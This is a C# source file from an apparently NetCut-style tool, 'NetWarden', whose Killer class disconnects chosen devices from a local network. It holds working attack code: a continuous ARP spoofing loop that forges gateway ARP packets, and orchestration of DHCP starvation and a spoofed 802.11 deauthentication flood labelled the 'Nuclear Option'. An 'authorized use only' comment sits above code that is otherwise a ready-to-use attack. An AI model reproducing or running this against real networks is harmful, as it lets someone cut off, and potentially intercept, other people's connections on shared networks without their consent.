using NetWarden.Core.Models;
using PacketDotNet;
using SharpPcap.LibPcap;

namespace NetWarden.Core.Services;

/// <summary>
/// Performs the "cutting" of devices. Implements the full Hybrid Approach:
///
///   Strategy 1 (always on)
///   ----------------------
///   Continuous ARP flooding/spoofing of each targeted client. Effective on
///   wired/Ethernet links and kept running on every link type.
///
///   Strategy 2 (WiFi only)
///   ----------------------
///   DHCP starvation via <see cref="DhcpStarver"/>. Engaged automatically when
///   the active link is WiFi, because ARP spoofing alone is unreliable over
///   802.11. Stops when all clients are restored.
///
///   Strategy 3 — Nuclear Option (WiFi only, requires monitor mode)
///   ---------------------------------------------------------------
///   Deauthentication attack via <see cref="DeauthAttacker"/>. Sends spoofed
///   IEEE 802.11 Deauthentication frames (AP→client AND client→AP) to forcibly
///   disconnect the target from the access point at the 802.11 layer. This is
///   the most aggressive strategy and is engaged on WiFi alongside DHCP
///   starvation when at least one client is cut.
///
///   If the adapter does not support monitor mode (e.g. many Windows adapters),
///   <see cref="DeauthAttacker"/> gracefully degrades and only Strategies 1+2
///   remain active. The GUI indicator reflects this.
///
/// AUTHORIZED USE ONLY — use only on networks you own or are permitted to test.
/// </summary>
internal class Killer : IDisposable
{
    private readonly Scanner _scanner;
    private readonly DeviceManager _deviceManager;
    private readonly LibPcapLiveDevice _device;
    private readonly CancellationTokenSource _cancellationTokenSource;
    private readonly DhcpStarver _dhcpStarver;
    private readonly DeauthAttacker _deauthAttacker;

    /// <summary>
    /// True when the Nuclear Option (deauth) is enabled by the user.
    /// When false, only Strategies 1 and 2 run (ARP + DHCP starvation).
    /// </summary>
    public bool NuclearOptionEnabled { get; private set; } = false;

    /// <summary>
    /// Whether the adapter supports monitor mode (required for deauth).
    /// Populated after the first attempt to start the deauth attacker.
    /// </summary>
    public bool IsMonitorModeSupported => _deauthAttacker.IsMonitorModeSupported;

    public Killer(Scanner scanner, DeviceManager deviceManager)
    {
        _scanner = scanner;
        _deviceManager = deviceManager;
        _device = _deviceManager.CreateDevice();
        _dhcpStarver = new DhcpStarver(deviceManager);
        _deauthAttacker = new DeauthAttacker(deviceManager);
        _cancellationTokenSource = new CancellationTokenSource();

        // Classify the active adapter once at startup so the hybrid logic and
        // the GUI indicator have a value to work with.
        NetworkTypeDetector.Detect(_deviceManager.GetDevice());

        StartKillerJob();
    }

    // -------------------------------------------------------------------------
    // Public cut / restore API
    // -------------------------------------------------------------------------

    public void Kill(Client victim)
    {
        var hasClient = _scanner.GetClients().TryGetValue(victim.Mac.ToString(), out Client? client);
        if (!hasClient) return;
        if (client!.IsLocalDevice() || client.IsGateway() || client.IsKilled) return;
        client!.IsKilled = true;

        UpdateHybridMode();
    }

    public void UnKill(Client victim)
    {
        var hasClient = _scanner.GetClients().TryGetValue(victim.Mac.ToString(), out Client? client);
        if (!hasClient) return;
        client!.IsKilled = false;

        UpdateHybridMode();
    }

    public void UnKillAll()
    {
        foreach (var client in _scanner.GetClients())
        {
            client.Value.IsKilled = false;
        }

        UpdateHybridMode();
    }

    // -------------------------------------------------------------------------
    // Nuclear Option toggle
    // -------------------------------------------------------------------------

    /// <summary>
    /// Enables the Nuclear Option (deauthentication attack) for all currently
    /// cut clients. Has no effect on wired links.
    /// </summary>
    public void EnableNuclearOption()
    {
        NuclearOptionEnabled = true;
        UpdateHybridMode();
    }

    /// <summary>
    /// Disables the Nuclear Option. Deauth flooding stops immediately; ARP and
    /// DHCP starvation continue as before.
    /// </summary>
    public void DisableNuclearOption()
    {
        NuclearOptionEnabled = false;
        _deauthAttacker.Stop();
    }

    // -------------------------------------------------------------------------
    // Hybrid mode orchestration
    // -------------------------------------------------------------------------

    /// <summary>
    /// Evaluates the current state (link type, cut clients, nuclear flag) and
    /// starts/stops Strategies 2 and 3 accordingly.
    /// Strategy 1 (ARP) always runs in <see cref="StartKillerJob"/>.
    /// </summary>
    private void UpdateHybridMode()
    {
        try
        {
            bool anyKilled = _scanner.GetClients().Values.Any(c => c.IsKilled);
            bool isWifi = NetworkTypeDetector.ShouldUseDhcpStarvation; // true on WiFi

            // Strategy 2: DHCP starvation
            if (isWifi && anyKilled)
                _dhcpStarver.Start();
            else
                _dhcpStarver.Stop();

            // Strategy 3: Nuclear Option (deauth)
            if (isWifi && anyKilled && NuclearOptionEnabled)
            {
                var killedClients = _scanner.GetClients().Values
                    .Where(c => c.IsKilled)
                    .Select(c => c.Mac)
                    .ToList();
                _deauthAttacker.StartForClients(killedClients, HostInfo.GatewayMac);
            }
            else
            {
                _deauthAttacker.Stop();
            }
        }
        catch { /* best-effort */ }
    }

    // -------------------------------------------------------------------------
    // Strategy 1: ARP spoofing loop (always on)
    // -------------------------------------------------------------------------

    private void SpoofTarget(Client client)
    {
        var arpPacket = new ArpPacket(ArpOperation.Request,
            targetHardwareAddress: client.Mac,
            targetProtocolAddress: client.Ip,
            senderHardwareAddress: HostInfo.HostMac,
            senderProtocolAddress: HostInfo.GatewayIp);

        var etherPacket = new EthernetPacket(
            sourceHardwareAddress: HostInfo.HostMac,
            destinationHardwareAddress: client.Mac,
            EthernetType.Arp)
        {
            PayloadPacket = arpPacket
        };
        _device.SendPacket(etherPacket.Bytes);
    }

    private void StartKillerJob()
    {
        Task.Run(async () =>
        {
            while (!_cancellationTokenSource.Token.IsCancellationRequested)
            {
                try
                {
                    foreach (var client in _scanner.GetClients())
                    {
                        if (client.Value.IsKilled)
                            SpoofTarget(client.Value);
                    }
                }
                catch { }
                await Task.Delay(1000);
            }
        });
    }

    // -------------------------------------------------------------------------

    public void Dispose()
    {
        GC.SuppressFinalize(this);

        UnKillAll();
        _deauthAttacker.Dispose();
        _dhcpStarver.Dispose();
        _cancellationTokenSource.Cancel();
        _device.Dispose();
    }
}
